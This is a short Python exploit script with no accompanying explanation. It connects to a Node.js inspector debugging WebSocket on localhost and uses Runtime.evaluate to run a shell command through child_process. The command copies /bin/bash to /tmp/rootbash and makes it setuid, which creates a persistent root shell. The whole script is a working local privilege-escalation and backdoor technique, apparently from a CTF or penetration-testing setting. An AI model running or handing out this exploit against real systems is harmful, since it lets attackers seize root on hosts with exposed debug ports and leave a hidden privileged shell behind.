import websocket, json
ws = websocket.create_connection('ws://127.0.0.1:9229/0e8809c7-fc0e-426d-9e16-0e9dff19842a')
payload = {
    'id': 1,
    'method': 'Runtime.evaluate',
    'params': {
        'expression': 'process.mainModule.require(\"child_process\").execSync(\"cp /bin/bash /tmp/rootbash; chmod u+s /tmp/rootbash\").toString()'
    }
}
ws.send(json.dumps(payload))
print(ws.recv())
ws.close()
